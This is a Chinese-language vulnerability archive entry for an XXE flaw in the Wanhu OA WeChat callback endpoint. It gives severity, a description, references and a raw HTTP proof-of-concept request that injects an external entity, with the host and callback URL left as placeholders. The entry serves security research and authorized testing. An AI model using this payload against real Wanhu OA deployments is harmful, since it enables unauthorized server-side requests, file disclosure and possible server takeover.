---
title: 万户OA /defaultroot/evo/weixin/WeiXin!callback.action XML 外部实体注入漏洞
cve: ''
severity: 高危
type: XML外部实体注入
vendor: 万户
product: 万户OA
published: '2026-01-16'
poc: Public
language: http
source: https://gobysec.net/updates#Wanhu
biupoc_url: https://poc.biu.life/ti/y8Y5ZBNLVe_jOv5D921vaWOv9nxdysmXXjONak_kqLxPJgxyntnAN8qU0n3J3oEsYuic1Cak-rO_yn0_-HEUTy0oI2Fv3vurw3lViCtWWv9WVcKucRC-aoOthBwcRZzreNu2qzPnL6PqIrmykg-y
references:
- https://cn-sec.com/archives/4414256.html
- https://idocdown.com/app/articles/blogs/detail/16892
- https://cn-sec.com/archives/4455942.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3GeneralWeb%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_33608000/article/details/136642212
---

# 万户OA /defaultroot/evo/weixin/WeiXin!callback.action XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/y8Y5ZBNLVe_jOv5D921vaWOv9nxdysmXXjONak_kqLxPJgxyntnAN8qU0n3J3oEsYuic1Cak-rO_yn0_-HEUTy0oI2Fv3vurw3lViCtWWv9WVcKucRC-aoOthBwcRZzreNu2qzPnL6PqIrmykg-y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML外部实体注入
- **影响产品**：万户OA
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

系统微信回调接口/defaultroot/evo/weixin/WeiXin!callback.action存在XML外部实体注入（XXE）漏洞，该接口接收XML格式的请求数据但未对XML实体进行过滤和限制。攻击者可构造包含恶意外部实体的XML数据发送至该接口，触发XXE漏洞，可导致服务器发起指定的网络请求（如DNS查询），若服务器配置不当，还可能读取服务器本地文件、执行恶意代码等，造成敏感信息泄露、服务器受控等严重风险。

## PoC

```http
POST /defaultroot/evo/weixin/WeiXin!callback.action HTTP/1.1
Host: 
Content-Type: application/xml
Content-Length: 198
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
Accept-Encoding: gzip
Connection: close

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://http://">]>
<xml>
<Encrypt>&xxe;</Encrypt>
<ToUserName>test</ToUserName>
</xml>
```

独立文件：[`pocs/2026/2026_万户oa-defaultroot-evo-weixin-weixin-callback-action-xml-外部实体注入漏洞.http`](../../pocs/2026/2026_万户oa-defaultroot-evo-weixin-weixin-callback-action-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Wanhu
- https://cn-sec.com/archives/4414256.html
- https://idocdown.com/app/articles/blogs/detail/16892
- https://cn-sec.com/archives/4455942.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3GeneralWeb%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_33608000/article/details/136642212
